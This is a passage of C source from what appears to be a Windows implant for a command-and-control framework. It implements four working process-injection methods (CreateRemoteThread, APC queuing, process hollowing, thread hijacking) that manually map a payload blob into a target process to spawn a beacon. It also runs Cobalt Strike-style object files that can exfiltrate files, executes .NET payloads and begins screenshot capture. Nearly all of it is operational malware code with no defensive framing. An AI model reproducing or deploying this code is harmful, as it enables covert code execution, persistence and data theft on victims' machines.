 *                        alertable wait (GUI/thread-pool threads do).
 *   processhollowing   - CREATE_SUSPENDED clone of the REFERENCED pid's
 *                        image (that pid itself is untouched), its host
 *                        image unmapped, the blob mapped in its place, the
 *                        clone's main thread redirected at the entry and
 *                        resumed.
 *   threadhijack       - suspend one of the target's threads, map the
 *                        blob, point the thread's RIP at the entry and
 *                        resume; after a grace period the thread's
 *                        original context is restored.
 *
 * All four share the same loader contract (the same minimal PE view
 * tools/blobtest.c's harness uses): parse the blob's headers (MZ/PE
 * signature, PE32+, entry RVA, SizeOfImage, ImageBase, section table,
 * .reloc), build the image in vaddr layout locally (zero-filled, sections
 * copied at their VirtualAddress), apply the blob's base relocations
 * against the remote base (delta = base - ImageBase; binify zeroes
 * ImageBase, so delta is normally just the base), and ship the whole
 * image in ONE WriteProcessMemory.
 *
 * The injected clone checks in with the payload id baked into the blob
 * and registers as a NEW agent (cloned-payload semantics, see
 * docs/protocol.md).
 */

#define BLOB_PE_SIG      0x00004550u /* "PE\0\0" */
#define BLOB_PE_MAGIC64  0x20bu      /* PE32+ optional header: blob is x64-only */
#define BLOB_MAX_IMAGE   (64u * 1024u * 1024u) /* sanity cap on SizeOfImage */

/* Points a CONTEXT's instruction pointer at the blob entry (x64: Rip,
 * i386: Eip - the field name differs per target). */
#if defined(__x86_64__)
#define BLOB_CTX_SET_IP(ctx, addr) ((ctx).Rip = (DWORD64)(uintptr_t)(addr))
#else
#define BLOB_CTX_SET_IP(ctx, addr) ((ctx).Eip = (DWORD)(uintptr_t)(addr))
#endif

/* Little-endian readers over the raw blob (blobtest.c's rd16/rd32). */
static uint16_t blob_rd16(const unsigned char *p)
{
    return (uint16_t)(p[0] | (p[1] << 8));
}

static uint32_t blob_rd32(const unsigned char *p)
{
    return (uint32_t)p[0] | ((uint32_t)p[1] << 8) | ((uint32_t)p[2] << 16) |
           ((uint32_t)p[3] << 24);
}

static uint64_t blob_rd64(const unsigned char *p)
{
    uint64_t v = 0;
    for (int b = 0; b < 8; b++) {
        v |= (uint64_t)p[b] << (8 * b);
    }
    return v;
}

/* Section header as laid out in the blob (40 bytes; only the first five
 * fields matter here - the same minimal view as tools/blobtest.c). */
typedef struct {
    uint8_t  name[8];
    uint32_t vsize;   /* VirtualSize */
    uint32_t vaddr;   /* VirtualAddress */
    uint32_t rawsize; /* SizeOfRawData */
    uint32_t rawoff;  /* PointerToRawData */
} blob_section;

/* Parsed blob headers + the .reloc section (NULL when absent). */
typedef struct {
    const unsigned char *secoff; /* first section header */
    uint16_t nsec;
    uint32_t entry_rva;
    uint32_t size_of_image;
    uint64_t image_base;
    const blob_section *reloc; /* NULL when the blob carries no .reloc */
} blob_pe;

/*
 * Parses the blob's PE headers. *out is filled on success; returns 0 on
 * success, -1 on a malformed/oversized blob (the caller reports it).
 */
static int blob_parse_pe(const unsigned char *f, size_t len, blob_pe *out)
{
    if (len < 64 || f[0] != 'M' || f[1] != 'Z') {
        return -1;
    }
    uint32_t pcoff = blob_rd32(f + 0x3c);
    /* size_t arithmetic: a pcoff near UINT32_MAX must not wrap past len */
    if ((size_t)pcoff + 24 > len || blob_rd32(f + pcoff) != BLOB_PE_SIG) {
        return -1;
    }
    uint16_t nsec = blob_rd16(f + pcoff + 6);
    uint16_t optsize = blob_rd16(f + pcoff + 20);
    const unsigned char *opt = f + pcoff + 24;
    if ((size_t)pcoff + 24 + optsize + (size_t)nsec * 40 > len) {
        return -1;
    }
    if (blob_rd16(opt) != BLOB_PE_MAGIC64) {
        return -1; /* PE32+ only: the pic blob is an x64 artifact */
    }

    memset(out, 0, sizeof *out);
    out->nsec = nsec;
    out->secoff = opt + optsize;
    out->entry_rva = blob_rd32(opt + 16);
    out->size_of_image = blob_rd32(opt + 0x38);
    out->image_base = blob_rd64(opt + 24);
    if (out->size_of_image < 0x1000 || out->size_of_image > BLOB_MAX_IMAGE ||
        out->entry_rva >= out->size_of_image) {
        return -1;
    }

    for (uint16_t i = 0; i < nsec; i++) {
        const blob_section *s = (const blob_section *)(out->secoff + (size_t)i * 40);
        if (!memcmp(s->name, ".reloc", 6)) {
            out->reloc = s;
        }
    }
    return 0;
}

/*
 * Applies the blob's base relocations to the locally built image (vaddr
 * layout) against *delta*. Mirrors blobtest.c's textbook fixup loop:
 * DIR32 (type 3) and DIR64 (type 10) entries only; type 0 padding and
 * anything else are skipped. Bounds are checked per entry against the
 * image extent - a malformed .reloc fails the whole task instead of
 * scribbling past the allocation. Returns 0 on success, -1 on a
 * truncated/oversized relocation block.
 */
static int blob_apply_relocs(unsigned char *image, size_t image_len,
                             const blob_section *reloc, uint64_t delta)
{
    if (!reloc) {
        return 0; /* nothing to fix (the blob always carries .reloc) */
    }
    if ((uint64_t)reloc->vaddr + reloc->vsize > image_len) {
        return -1; /* .reloc section itself outside the image extent */
    }
    const unsigned char *p = image + reloc->vaddr;
    const unsigned char *end = p + reloc->vsize;
    while (p + 8 <= end) {
        uint32_t page_rva = blob_rd32(p);
        uint32_t bsize = blob_rd32(p + 4);
        if (bsize < 8 || p + bsize > end) {
            return -1;
        }
        uint32_t n = (bsize - 8) / 2;
        const uint16_t *ents = (const uint16_t *)(p + 8);
        for (uint32_t i = 0; i < n; i++) {
            uint32_t type = ents[i] >> 12;
            size_t off = (size_t)page_rva + (ents[i] & 0xFFF);
            unsigned char *addr = image + off;
            if (type == 3) { /* DIR32 */
                if (off + 4 > image_len) {
                    return -1;
                }
                *(uint32_t *)addr += (uint32_t)delta;
            } else if (type == 10) { /* DIR64 */
                if (off + 8 > image_len) {
                    return -1;
                }
                *(uint64_t *)addr += delta;
            }
            /* type 0 (padding) and anything else: nothing to do. */
        }
        p += bsize;
    }
    return 0;
}

/*
 * Builds the vaddr-layout image from a parsed blob: zero-filled (so .bss
 * and section padding read as zero), each section's raw data copied at
 * its VirtualAddress. NOT yet relocated. Caller xfrees; NULL on section
 * overflow or OOM.
 */
static unsigned char *blob_build_image(const unsigned char *blob,
                                       size_t blob_len, const blob_pe *pe)
{
    unsigned char *image = (unsigned char *)xcalloc(1, pe->size_of_image);
    if (!image) {
        return NULL;
    }
    for (uint16_t i = 0; i < pe->nsec; i++) {
        const blob_section *s =
            (const blob_section *)(pe->secoff + (size_t)i * 40);
        uint32_t span = s->vsize > s->rawsize ? s->vsize : s->rawsize;
        if ((uint64_t)s->vaddr + span > pe->size_of_image) {
            xfree(image);
            return NULL;
        }
        if (s->rawsize && (uint64_t)s->rawoff + s->rawsize <= blob_len) {
            memcpy(image + s->vaddr, blob + s->rawoff, s->rawsize);
        }
    }
    return image;
}

/*
 * Ships an already-allocated remote image: applies the blob's base
 * relocations against *base* (delta = base - ImageBase), then ONE
 * WriteProcessMemory of the whole image. Consumes *image (always frees
 * it). Returns 0 on success, -1 on a malformed .reloc, -2 with *err_out =
 * GetLastError on a failed/short write.
 */
static int blob_ship_image(HANDLE hproc, const blob_pe *pe,
                           unsigned char **image, LPVOID base,
                           DWORD *err_out)
{
    unsigned char *img = *image;
    *image = NULL;
    uint64_t delta = (uint64_t)(uintptr_t)base - pe->image_base;
    if (blob_apply_relocs(img, pe->size_of_image, pe->reloc, delta) != 0) {
        xfree(img);
        return -1;
    }
    SIZE_T written = 0;
    if (!api.WriteProcessMemory(hproc, base, img, pe->size_of_image,
                                &written) ||
        written != pe->size_of_image) {
        *err_out = api.GetLastError();
        xfree(img);
        return -2;
    }
    xfree(img);
    return 0;
}

/*
 * First thread of *pid whose handle OpenThread(*thread_access) can open
 * (THREAD_SET_CONTEXT for QueueUserAPC; the hijack method also needs
 * GET/SET_CONTEXT and SUSPEND_RESUME). Returns the handle - caller
 * closes - and stores its id in *tid_out; NULL when the process has no
 * openable thread.
 */
static HANDLE open_target_thread(DWORD pid, DWORD thread_access,
                                 DWORD *tid_out)
{
    HANDLE snap = api.CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0);
    if (snap == INVALID_HANDLE_VALUE) {
        return NULL;
    }
    THREADENTRY32 te;
    memset(&te, 0, sizeof(te));
    te.dwSize = sizeof(te);
    HANDLE h = NULL;
    if (api.Thread32First(snap, &te)) {
        do {
            if (te.th32OwnerProcessID != pid) {
                continue;
            }
            h = api.OpenThread(thread_access, FALSE, te.th32ThreadID);
            if (h) {
                *tid_out = te.th32ThreadID;
                break;
            }
        } while (api.Thread32Next(snap, &te));
    }
    api.CloseHandle(snap);
    return h;
}

/* ---- method: createremotethread --------------------------------------- */

/*
 * Map the blob, CreateRemoteThread(base + entry). pic_main spawns the
 * beacon on its own thread and returns - waiting on that thread is the
 * success signal.
 */
static void inject_remote_thread(const wire_task *task, const blob_pe *pe,
                                 unsigned char **image, task_result *out)
{
    HANDLE hproc = api.OpenProcess(PROCESS_VM_OPERATION | PROCESS_VM_WRITE |
                                       PROCESS_CREATE_THREAD,
                                   FALSE, (DWORD)task->pid);
    if (!hproc) {
        result_fail(out, "OpenProcess(%lu) failed (error %lu)",
                    (unsigned long)task->pid, (unsigned long)api.GetLastError());
        return;
    }

    LPVOID base = api.VirtualAllocEx(hproc, NULL, pe->size_of_image,
                                     MEM_COMMIT | MEM_RESERVE,
                                     PAGE_EXECUTE_READWRITE);
    if (!base) {
        DWORD err = api.GetLastError();
        api.CloseHandle(hproc);
        xfree(*image);
        *image = NULL;
        result_fail(out, "VirtualAllocEx(%lu) failed (error %lu)",
                    (unsigned long)pe->size_of_image, (unsigned long)err);
        return;
    }

    DWORD err = 0;
    int rc = blob_ship_image(hproc, pe, image, base, &err);
    if (rc != 0) {
        api.VirtualFree(base, 0, MEM_RELEASE);
        api.CloseHandle(hproc);
        if (rc == -1) {
            result_fail(out, "malformed .reloc section in payload");
        } else {
            result_fail(out, "WriteProcessMemory failed (error %lu)",
                        (unsigned long)err);
        }
        return;
    }

    HANDLE hthread = api.CreateRemoteThread(
        hproc, NULL, 0,
        (LPTHREAD_START_ROUTINE)(void *)(uintptr_t)
            ((unsigned char *)base + pe->entry_rva),
        NULL, 0, NULL);
    if (!hthread) {
        DWORD terr = api.GetLastError();
        api.CloseHandle(hproc);
        result_fail(out, "CreateRemoteThread failed (error %lu)",
                    (unsigned long)terr);
        return;
    }

    /* pic_main spawns the beacon on its own thread and returns; the
     * wait is the success signal (a hang means the entry never ran). */
    DWORD wait = api.WaitForSingleObject(hthread, 5000);
    api.CloseHandle(hthread);
    api.CloseHandle(hproc);

    out->exit_code = 0;
    char msg[256];
    pic_snprintf(msg, sizeof(msg),
                 "injected PID %lu via createremotethread: base 0x%lx, "
                 "%lu bytes written%s",
                 (unsigned long)task->pid,
                 (unsigned long)(uintptr_t)base,
                 (unsigned long)pe->size_of_image,
                 wait == WAIT_OBJECT_0 ? "" : " (entry did not return in 5s)");
    msg[sizeof(msg) - 1] = '\0';
    out->stdout_str = xstrdup(msg);
}

/* ---- method: apc -------------------------------------------------------- */

/*
 * Map the blob, QueueUserAPC(entry) on the target's first openable
 * thread. No new thread is created; the entry runs whenever that thread
 * next enters an alertable wait (it spawns the beacon and returns, so
 * the thread's own flow is undisturbed afterwards).
 */
static void inject_apc(const wire_task *task, const blob_pe *pe,
                       unsigned char **image, task_result *out)
{
    HANDLE hproc = api.OpenProcess(PROCESS_VM_OPERATION | PROCESS_VM_WRITE,
                                   FALSE, (DWORD)task->pid);
    if (!hproc) {
        result_fail(out, "OpenProcess(%lu) failed (error %lu)",
                    (unsigned long)task->pid, (unsigned long)api.GetLastError());
        return;
    }

    DWORD tid = 0;
    HANDLE hthread = open_target_thread(task->pid, THREAD_SET_CONTEXT, &tid);
    if (!hthread) {
        api.CloseHandle(hproc);
        xfree(*image);
        *image = NULL;
        result_fail(out, "no openable thread in PID %lu (error %lu)",
                    (unsigned long)task->pid, (unsigned long)api.GetLastError());
        return;
    }

    LPVOID base = api.VirtualAllocEx(hproc, NULL, pe->size_of_image,
                                     MEM_COMMIT | MEM_RESERVE,
                                     PAGE_EXECUTE_READWRITE);
    if (!base) {
        DWORD err = api.GetLastError();
        api.CloseHandle(hthread);
        api.CloseHandle(hproc);
        xfree(*image);
        *image = NULL;
        result_fail(out, "VirtualAllocEx(%lu) failed (error %lu)",
                    (unsigned long)pe->size_of_image, (unsigned long)err);
        return;
    }

    DWORD err = 0;
    int rc = blob_ship_image(hproc, pe, image, base, &err);
    if (rc != 0) {
        api.VirtualFree(base, 0, MEM_RELEASE);
        api.CloseHandle(hthread);
        api.CloseHandle(hproc);
        if (rc == -1) {
            result_fail(out, "malformed .reloc section in payload");
        } else {
            result_fail(out, "WriteProcessMemory failed (error %lu)",
                        (unsigned long)err);
        }
        return;
    }

    if (!api.QueueUserAPC((PAPCFUNC)(void *)(uintptr_t)
                              ((unsigned char *)base + pe->entry_rva),
                          hthread, 0)) {
        DWORD qerr = api.GetLastError();
        api.CloseHandle(hthread);
        api.CloseHandle(hproc);
        result_fail(out, "QueueUserAPC failed (error %lu)",
                    (unsigned long)qerr);
        return;
    }
    api.CloseHandle(hthread);
    api.CloseHandle(hproc);

    out->exit_code = 0;
    char msg[256];
    pic_snprintf(msg, sizeof(msg),
                 "APC queued on thread %lu of PID %lu: base 0x%lx, %lu bytes "
                 "written; the entry runs when that thread next enters an "
                 "alertable wait",
                 (unsigned long)tid, (unsigned long)task->pid,
                 (unsigned long)(uintptr_t)base,
                 (unsigned long)pe->size_of_image);
    msg[sizeof(msg) - 1] = '\0';
    out->stdout_str = xstrdup(msg);
}

/* ---- method: processhollowing ------------------------------------------- */

/*
 * CREATE_SUSPENDED clone of the REFERENCED pid's image (that pid itself
 * is untouched), the clone's host image unmapped, the blob mapped in its
 * place (preferring the vacated base), the clone's suspended main thread
 * redirected at the entry and resumed.
 */
static void inject_hollowing(const wire_task *task, const blob_pe *pe,
                             unsigned char **image, task_result *out)
{
    /* 1. the referenced process's executable path (the image source) */
    HANDLE hsrc = api.OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE,
                                  (DWORD)task->pid);
    if (!hsrc) {
        result_fail(out, "OpenProcess(%lu) failed (error %lu)",
                    (unsigned long)task->pid, (unsigned long)api.GetLastError());
        return;
    }
    char exe[1024];
    DWORD exe_len = sizeof(exe);
    BOOL have_path = api.QueryFullProcessImageNameA(hsrc, 0, exe, &exe_len) != 0;
    DWORD path_err = api.GetLastError();
    api.CloseHandle(hsrc);
    if (!have_path) {
        xfree(*image);
        *image = NULL;
        result_fail(out, "cannot query the image path of PID %lu (error %lu)",
                    (unsigned long)task->pid, (unsigned long)path_err);
        return;
    }

    /* 2. a suspended clone of that image */
    STARTUPINFOA si;
    PROCESS_INFORMATION pi;
    memset(&si, 0, sizeof(si));
    si.cb = sizeof(si);
    memset(&pi, 0, sizeof(pi));
    if (!api.CreateProcessA(exe, NULL, NULL, NULL, FALSE, CREATE_SUSPENDED,
                            NULL, NULL, &si, &pi)) {
        DWORD err = api.GetLastError();
        xfree(*image);
        *image = NULL;
        result_fail(out, "CreateProcessA(%s) failed (error %lu)", exe,
                    (unsigned long)err);
        return;
    }

    /* 3. unmap the clone's host image (best effort: the first module
     *    entry of a fresh process is the exe itself) */
    LPVOID img_base = NULL;
    HANDLE snap = api.CreateToolhelp32Snapshot(TH32CS_SNAPMODULE,
                                               pi.dwProcessId);
    if (snap != INVALID_HANDLE_VALUE) {
        MODULEENTRY32 me;
        memset(&me, 0, sizeof(me));
        me.dwSize = sizeof(me);
        if (api.Module32First(snap, &me)) {
            img_base = (LPVOID)me.modBaseAddr;
        }
        api.CloseHandle(snap);
    }
    if (img_base && api.NtUnmapViewOfSection) {
        api.NtUnmapViewOfSection(pi.hProcess, img_base);
    }

    /* 4. map the blob into the vacated base (fall back to anywhere) */
    LPVOID base = NULL;
    if (img_base) {
        base = api.VirtualAllocEx(pi.hProcess, img_base, pe->size_of_image,
                                  MEM_COMMIT | MEM_RESERVE,
                                  PAGE_EXECUTE_READWRITE);
    }
    if (!base) {
        base = api.VirtualAllocEx(pi.hProcess, NULL, pe->size_of_image,
                                  MEM_COMMIT | MEM_RESERVE,
                                  PAGE_EXECUTE_READWRITE);
    }
    if (!base) {
        DWORD err = api.GetLastError();
        api.TerminateProcess(pi.hProcess, 1);
        api.CloseHandle(pi.hThread);
        api.CloseHandle(pi.hProcess);
        xfree(*image);
        *image = NULL;
        result_fail(out, "VirtualAllocEx(%lu) failed (error %lu)",
                    (unsigned long)pe->size_of_image, (unsigned long)err);
        return;
    }

    DWORD err = 0;
    int rc = blob_ship_image(pi.hProcess, pe, image, base, &err);
    if (rc != 0) {
        api.TerminateProcess(pi.hProcess, 1);
        api.CloseHandle(pi.hThread);
        api.CloseHandle(pi.hProcess);
        if (rc == -1) {
            result_fail(out, "malformed .reloc section in payload");
        } else {
            result_fail(out, "WriteProcessMemory failed (error %lu)",
                        (unsigned long)err);
        }
        return;
    }

    /* 5. redirect the clone's suspended main thread at the entry and
     *    resume it (its loader frame is gone with the unmapped image) */
    CONTEXT ctx;
    memset(&ctx, 0, sizeof(ctx));
    ctx.ContextFlags = CONTEXT_CONTROL;
    BOOL ctx_ok = api.GetThreadContext(pi.hThread, &ctx) != 0;
    DWORD ctx_err = api.GetLastError();
    if (ctx_ok) {
        ctx.ContextFlags = CONTEXT_CONTROL;
        BLOB_CTX_SET_IP(ctx, (unsigned char *)base + pe->entry_rva);
        ctx_ok = api.SetThreadContext(pi.hThread, &ctx) != 0;
        ctx_err = api.GetLastError();
    }
    api.ResumeThread(pi.hThread);
    api.CloseHandle(pi.hThread);
    api.CloseHandle(pi.hProcess);
    if (!ctx_ok) {
        result_fail(out,
                    "hollowed PID spawned but its main thread could not be "
                    "redirected (error %lu); it was resumed anyway",
                    (unsigned long)ctx_err);
        return;
    }

    out->exit_code = 0;
    char msg[1280];
    pic_snprintf(msg, sizeof(msg),
                 "hollowed new PID %lu (suspended clone of PID %lu's image "
                 "%s): base 0x%lx, %lu bytes written, main thread resumed at "
                 "the entry",
                 (unsigned long)pi.dwProcessId, (unsigned long)task->pid, exe,
                 (unsigned long)(uintptr_t)base,
                 (unsigned long)pe->size_of_image);
    msg[sizeof(msg) - 1] = '\0';
    out->stdout_str = xstrdup(msg);
}

/* ---- method: threadhijack ------------------------------------------------ */

/*
 * Suspend one of the target's threads, map the blob, point the thread's
 * RIP at the entry and resume. The entry spawns the beacon and returns
 * (walking the thread's original stack); after a grace period the
 * thread's saved context is restored so the target keeps running.
 */
static void inject_thread_hijack(const wire_task *task, const blob_pe *pe,
                                 unsigned char **image, task_result *out)
{
    HANDLE hproc = api.OpenProcess(PROCESS_VM_OPERATION | PROCESS_VM_WRITE,
                                   FALSE, (DWORD)task->pid);
    if (!hproc) {
        result_fail(out, "OpenProcess(%lu) failed (error %lu)",
                    (unsigned long)task->pid, (unsigned long)api.GetLastError());
        return;
    }

    DWORD tid = 0;
    HANDLE hthread =
        open_target_thread(task->pid,
                           THREAD_SET_CONTEXT | THREAD_GET_CONTEXT |
                               THREAD_SUSPEND_RESUME,
                           &tid);
    if (!hthread) {
        api.CloseHandle(hproc);
        xfree(*image);
        *image = NULL;
        result_fail(out, "no openable thread in PID %lu (error %lu)",
                    (unsigned long)task->pid, (unsigned long)api.GetLastError());
        return;
    }

    if (api.SuspendThread(hthread) == (DWORD)-1) {
        DWORD err = api.GetLastError();
        api.CloseHandle(hthread);
        api.CloseHandle(hproc);
        xfree(*image);
        *image = NULL;
        result_fail(out, "SuspendThread(%lu) failed (error %lu)",
                    (unsigned long)tid, (unsigned long)err);
        return;
    }

    CONTEXT ctx;
    memset(&ctx, 0, sizeof(ctx));
    ctx.ContextFlags = CONTEXT_INTEGER | CONTEXT_CONTROL;
    BOOL have_ctx = api.GetThreadContext(hthread, &ctx) != 0;
    CONTEXT saved = ctx; /* the thread's original context, for the restore */

    LPVOID base = api.VirtualAllocEx(hproc, NULL, pe->size_of_image,
                                     MEM_COMMIT | MEM_RESERVE,
                                     PAGE_EXECUTE_READWRITE);
    if (!base) {
        DWORD err = api.GetLastError();
        api.ResumeThread(hthread); /* never leave it suspended on failure */
        api.CloseHandle(hthread);
        api.CloseHandle(hproc);
        xfree(*image);
        *image = NULL;
        result_fail(out, "VirtualAllocEx(%lu) failed (error %lu)",
                    (unsigned long)pe->size_of_image, (unsigned long)err);
        return;
    }

    DWORD err = 0;
    int rc = blob_ship_image(hproc, pe, image, base, &err);
    if (rc != 0) {
        api.VirtualFree(base, 0, MEM_RELEASE);
        api.ResumeThread(hthread);
        api.CloseHandle(hthread);
        api.CloseHandle(hproc);
        if (rc == -1) {
            result_fail(out, "malformed .reloc section in payload");
        } else {
            result_fail(out, "WriteProcessMemory failed (error %lu)",
                        (unsigned long)err);
        }
        return;
    }

    if (have_ctx) {
        ctx.ContextFlags = CONTEXT_CONTROL;
        BLOB_CTX_SET_IP(ctx, (unsigned char *)base + pe->entry_rva);
        api.SetThreadContext(hthread, &ctx);
    }
    api.ResumeThread(hthread);

    /* Grace: the entry resolves its imports, spawns the beacon thread
     * and returns within milliseconds. Then put the thread back exactly
     * where it was (its post-entry `ret` walks the original stack; the
     * restore snaps it home). */
    api.Sleep(500);
    if (have_ctx) {
        api.SuspendThread(hthread);
        saved.ContextFlags = CONTEXT_INTEGER | CONTEXT_CONTROL;
        api.SetThreadContext(hthread, &saved);
        api.ResumeThread(hthread);
    }
    api.CloseHandle(hthread);
    api.CloseHandle(hproc);

    out->exit_code = 0;
    char msg[256];
    pic_snprintf(msg, sizeof(msg),
                 "hijacked thread %lu of PID %lu: base 0x%lx, %lu bytes "
                 "written, original context %s",
                 (unsigned long)tid, (unsigned long)task->pid,
                 (unsigned long)(uintptr_t)base,
                 (unsigned long)pe->size_of_image,
                 have_ctx ? "restored"
                          : "NOT restored (GetThreadContext failed)");
    msg[sizeof(msg) - 1] = '\0';
    out->stdout_str = xstrdup(msg);
}

/* ---- dispatch ------------------------------------------------------------ */

static void do_inject(const wire_task *task, size_t count, task_result *out)
{
    (void)count;
    const char *method = wire_arg_path(task, count);
    if (!method || !*method) {
        result_fail(out, "missing 'method' argument");
        return;
    }
    if (!task->pid) {
        result_fail(out, "missing 'pid' argument");
        return;
    }
    if (!task->data || !task->data_len) {
        result_fail(out, "no payload data (payload artifact missing?)");
        return;
    }
    if (task->data_len > IMPLANT_MAX_FILE) {
        result_fail(out, "payload too large (max %d bytes)", IMPLANT_MAX_FILE);
        return;
    }

    const unsigned char *blob = (const unsigned char *)task->data;
    blob_pe pe;
    if (blob_parse_pe(blob, task->data_len, &pe) != 0) {
        result_fail(out, "payload is not a manual-map-ready PE32+ blob");
        return;
    }
    unsigned char *image = blob_build_image(blob, task->data_len, &pe);
    if (!image) {
        result_fail(out, "payload sections overflow the image (or OOM)");
        return;
    }

    if (strcmp(method, "createremotethread") == 0) {
        inject_remote_thread(task, &pe, &image, out);
    } else if (strcmp(method, "apc") == 0) {
        inject_apc(task, &pe, &image, out);
    } else if (strcmp(method, "processhollowing") == 0) {
        inject_hollowing(task, &pe, &image, out);
    } else if (strcmp(method, "threadhijack") == 0) {
        inject_thread_hijack(task, &pe, &image, out);
    } else {
        xfree(image);
        result_fail(out,
                    "unknown inject method '%s' (known: apc, "
                    "createremotethread, processhollowing, threadhijack)",
                    method);
    }
}

/* ---- bof ------------------------------------------------------------------ */

/*
 * Runs a COFF object (task 22). The raw object rides TK_DATA (the server
 * resolved bof_id -> stored bytes at dispatch time, the inject precedent);
 * argv is the repeated TK_ARG list and the pack format (one char per
 * argument, the dotnet-mode TK_PATH precedent) rides TK_PATH - together
 * bof_run packs them into the Cobalt Strike datap blob (see src/bof.h).
 * The BOF's Beacon API output (BeaconOutput / BeaconPrintf) becomes the
 * task's stdout; a file the BOF exfiltrated through the CALLBACK_FILE*
 * shims rides the result's data payload (RES_DATA + RES_FILENAME) - the
 * server lands it in the Downloads table; loader failures fail the task
 * with a descriptive message (any partial output is kept on stdout).
 */
static void do_bof(const wire_task *task, size_t count, task_result *out)
{
    if (!task->data || !task->data_len) {
        result_fail(out, "no bof object (bof data missing?)");
        return;
    }
    if (task->data_len > IMPLANT_MAX_FILE) {
        result_fail(out, "bof object too large (max %d bytes)", IMPLANT_MAX_FILE);
        return;
    }

    /* The pack format rides TK_PATH for bof tasks (the dotnet-mode
     * precedent): one char per TK_ARG ('z'/'Z'/'i'/'s'/'b'), selecting
     * how each argument is packed into the datap blob. Absent/empty =
     * every argument is a string field (the pre-typed-args behavior).
     * A length mismatch means a corrupted or mixed-version task - fail
     * loudly rather than mispack. */
    const char *format = NULL;
    if (task->path.data && task->path.len) {
        if (task->path.len != count) {
            result_fail(out, "bof pack format length %lu != %lu arguments",
                        (unsigned long)task->path.len, (unsigned long)count);
            return;
        }
        format = task->path.data;
    }

    /* argv: NUL-terminated copy of the repeated TK_ARG list (the strings
     * themselves are owned by the parsed task; only the pointer array is
     * ours - bof_run packs it into the datap blob the BOF's go() gets). */
    const wire_str *args_list = wire_args_list(task, count);
    char **argv = NULL;
    if (count) {
        argv = (char **)xcalloc(count + 1, sizeof(*argv));
        if (!argv) {
            result_fail(out, "oom building argv");
            return;
        }
        for (size_t i = 0; i < count; i++) {
            argv[i] = (char *)(args_list[i].data ? args_list[i].data : "");
        }
    }

    strbuf sb;
    sb_init(&sb);
    char err[256];
    bof_file file = {0}; /* bof_run fills it on success only; zeroed so the
                          * failure path's xfrees are no-ops */
    int rc = bof_run(task->data, task->data_len, (int)count, argv, format,
                     &sb, err, sizeof(err), &file);
    xfree(argv);

    if (rc == 0) {
        out->exit_code = 0;
        out->stdout_str = sb.data ? sb.data : xstrdup("");
        /* A BOF that exfiltrated a file (CALLBACK_FILE*) reports it as
         * the result's data payload; bof_run handed us both buffers. */
        if (file.name || file.data) {
            out->data = file.data;
            out->data_len = file.len;
            out->file_name = file.name;
        }
    } else {
        result_fail(out, "%s", err);
        if (sb.data) {
            out->stdout_str = sb.data; /* partial output, when any */
        }
    }
}

/*
 * Runs a stored/uploaded .NET executable (wire task 23 "dotnet"; see
 * docs/protocol.md "Dotnet", the executors are src/dotnet.c). The mode
 * rides TK_PATH ("inline" = .NET Framework hosting in the implant
 * process, anything else = a spawned process - the server pins exactly
 * one of the two at task creation); the file rides TK_DATA and argv the
 * repeated TK_ARG list, exactly like bof.
 */
static void do_dotnet(const wire_task *task, size_t count, task_result *out)
{
    if (!task->data || !task->data_len) {
        result_fail(out, "no dotnet file (dotnet data missing?)");
        return;
    }
    int inline_mode = task->path.data && strcmp(task->path.data, "inline") == 0;

    /* argv: NUL-terminated copy of the repeated TK_ARG list (the strings
     * themselves are owned by the parsed task; only the pointer array is
     * ours - dotnet_run packs it into the command line / inline meta). */
    const wire_str *args_list = wire_args_list(task, count);
    char **argv = NULL;
    if (count) {
        argv = (char **)xcalloc(count + 1, sizeof(*argv));
        if (!argv) {
            result_fail(out, "oom building argv");
            return;
        }
        for (size_t i = 0; i < count; i++) {
            argv[i] = (char *)(args_list[i].data ? args_list[i].data : "");
        }
    }

    strbuf stdout_sb, stderr_sb;
    sb_init(&stdout_sb);
    sb_init(&stderr_sb);
    int exit_code = -1;
    char err[256];
    int rc = dotnet_run(inline_mode, task->data, task->data_len, (int)count,
                        argv, &stdout_sb, &stderr_sb, &exit_code, err,
                        sizeof(err));
    xfree(argv);

    if (rc == 0) {
        out->exit_code = exit_code;
        out->stdout_str = stdout_sb.data ? stdout_sb.data : xstrdup("");
        out->stderr_str = stderr_sb.data ? stderr_sb.data : xstrdup("");
    } else {
        result_fail(out, "%s", err);
        /* Partial output kept on a failed run (bof precedent). */
        if (stdout_sb.data) {
            out->stdout_str = stdout_sb.data;
        } else {
            sb_free(&stdout_sb);
        }
        if (stderr_sb.data) {
            out->stderr_str = stderr_sb.data;
        } else {
            sb_free(&stderr_sb);
        }
    }
}

/* ------------------------------------------------------------------ */
/* screenshot - GDI capture, GDI+ encode (resolved at runtime)         */
/* ------------------------------------------------------------------ */

/*
 * The w32api gdiplus headers are C++-flavored and the import library
 * decorates x86 stdcall names, so the few GDI+ entry points we need are
 * resolved from gdiplus.dll at runtime (its exports are undecorated on
 * every architecture). Struct layouts mirror the MS/w32api GDI+ headers.
 */
typedef LONG GpStatusT;

typedef struct {
    UINT32 GdiplusVersion;
    void  *DebugEventCallback;
    int    SuppressBackgroundThread; /* BOOL */
    int    SuppressExternalCodecs;   /* BOOL */
} gdiplus_startup_input;

typedef struct {
    GUID  Guid;
    ULONG NumberOfValues;
    ULONG Type; /* EncoderParameterValueType: 4 = long */
    void *Value;
} gdiplus_encoder_parameter;

typedef struct {
    UINT Count;
    gdiplus_encoder_parameter Parameter[1];
} gdiplus_encoder_parameters;

typedef GpStatusT(WINAPI *fn_gdiplus_startup)(ULONG_PTR *,
                                              const gdiplus_startup_input *,
                                              void *);
typedef void (WINAPI *fn_gdiplus_shutdown)(ULONG_PTR);
typedef GpStatusT(WINAPI *fn_gdip_create_bitmap)(HBITMAP, HPALETTE, void **);
typedef GpStatusT(WINAPI *fn_gdip_save_image)(void *, LPCWSTR, const GUID *,
                                              const gdiplus_encoder_parameters *);
typedef GpStatusT(WINAPI *fn_gdip_dispose_image)(void *);

/* Well-known GDI+ CLSIDs, hardcoded so no uuid/ole32 link is needed. */
static const GUID GDIPLUS_CLSID_JPEG =
    {0x557CF406, 0x1A04, 0x11D3, {0x9A, 0x73, 0x00, 0x00, 0xF8, 0x1E, 0xF3, 0x2E}};
static const GUID GDIPLUS_CLSID_PNG =
    {0xB96B3CAB, 0x0728, 0x11D3, {0x9D, 0x7B, 0x00, 0x00, 0xF8, 0x1E, 0xF3, 0x2E}};
static const GUID GDIPLUS_QUALITY_GUID =
    {0x1D5BE4B5, 0xFA4A, 0x452D, {0x9C, 0xDD, 0x7D, 0xB5, 0x51, 0x78, 0xE0, 0x87}};

